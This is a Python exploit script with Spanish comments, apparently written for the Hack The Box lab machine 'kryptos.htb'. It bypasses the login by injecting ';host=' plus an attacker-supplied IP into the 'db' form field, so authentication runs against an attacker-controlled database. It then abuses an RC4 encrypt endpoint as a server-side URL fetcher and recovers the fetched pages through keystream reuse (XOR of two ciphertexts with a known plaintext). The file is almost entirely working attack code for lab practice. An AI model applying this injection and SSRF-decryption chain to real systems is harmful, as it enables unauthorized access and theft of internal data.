import base64, re, requests, signal, sys
from argparse import ArgumentParser

def exit_handler(param1, param2):
    print("\n[+] Saliendo de la aplicacion")
    sys.exit(1)
signal.signal(signal.SIGINT, exit_handler)

session = requests.Session()
def getToken():
    source_code = session.get(url='http://kryptos.htb/')
    token = re.search(r'value="([a-f0-9]{64})"', source_code.text)[1]
    return token

def get_ciphertext(web_page):
    try:
        parametros = {
            "cipher": "RC4",
            "url": web_page
        }
        response = session.get(url='http://kryptos.htb/encrypt.php', params=parametros)
        return re.search(r'"output">(.+?)<', response.text)[1]
    except TypeError as e:
        print(f"[-] Ha surgido un error al obtener texto cifrado {e}")
    return None

def decrypt():
    with open("ciphertext1", "rb") as f1:#texto cifrado con A
        C1 = base64.b64decode(f1.read().strip())
    with open("ciphertext2", "rb") as f2:
        C2 = base64.b64decode(f2.read().strip())
    with open("message1", "rb") as f3:#mensaje en texto plano con A
        M1 = f3.read()

    # C1 ⊕ C2
    C = bytes([x ^ y for x, y in zip(C1, C2)])

    # C1 ⊕ C2 ⊕ M1 = M2
    M2 = bytes([x ^ y for x, y in zip(M1, C)])
    #print(M2.decode("utf-8"))
    print(M2.decode("utf-8", errors='ignore'))

def main(localhost):
    try:
        headers_url = {
            "Content-Type": "application/x-www-form-urlencoded"
        }

        data_post = f'username=admin&password=admin&db=cryptor;host={localhost}&token={getToken()}&login='
        reponse = session.post(url='http://kryptos.htb/index.php', data=data_post, headers=headers_url)

        while True:
            web = input("kryptos>")
            if web.lower() == 'exit':
                sys.exit(0)
            '''
            Escribe texto cifrado en archivo ciphertext2
            '''
            texto_cifrado = get_ciphertext(web)
            if texto_cifrado is not None:
                with open('ciphertext2', 'w') as f:
                    f.write(texto_cifrado)

                #Texto descifrado
                decrypt()
            else:
                print("[-] No es posible obtener el texto descifrado")
    except requests.exceptions.RequestException as e:
        print(f'Error en las peticiones web {e}')

if __name__ == '__main__':
    parser = ArgumentParser()
    parser.add_argument('-l', '--localhost', help='Direccion IP de la base de datos', required=True)
    args = parser.parse_args()

    main(args.localhost)
